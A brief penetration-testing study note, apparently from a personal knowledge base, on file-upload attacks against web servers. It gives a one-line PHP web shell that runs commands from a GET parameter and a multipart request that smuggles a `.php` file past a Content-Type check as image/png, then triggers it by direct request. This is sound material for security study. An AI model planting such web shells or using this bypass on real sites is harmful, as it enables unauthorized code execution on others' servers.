---
tags:
  - web
  - file-upload
  - rce
  - pentest
---
# File Upload - Static Handling & Content-Type Bypass

## How Web Servers Handle Uploaded Files
Servers rely on MIME mappings and file extensions to decide what to do with a request (e.g., `GET /uploads/avatar.jpg`):
- **Static files (`.jpg`, `.png`, `.html`):** Served directly to the browser as-is.
- **Server-side scripts (`.php`, `.aspx`):** Passed to an interpreter to execute instead of being returned directly (if misconfigured, the server may dump the raw source code).

## Unrestricted Web Shell Deployment
A minimal PHP web shell can read files or execute commands via HTTP:
```php
<?php echo file_get_contents('/path/to/target/file'); ?>

// Command execution via GET parameter
<?php echo system($_GET['command']); ?>
```

## Bypassing `Content-Type` Validation
If the server validates only the `Content-Type` header in the multipart upload request, change it to an allowed image MIME type while keeping the `.php` extension:
```http
Content-Disposition: form-data; name="avatar"; filename="test.php"
Content-Type: image/png
```
After uploading, request the file directly (for example, changing `GET /my-account/avatar` to `GET /files/avatars/test.php`) to trigger execution.

## Related
- [[File Upload - Web Shells Basics]]
- [[File Upload - Path Traversal & Blacklist Bypasses (.htaccess, web.config)]]
- [[File Upload - Magic Bytes & Polyglots (exiftool)]]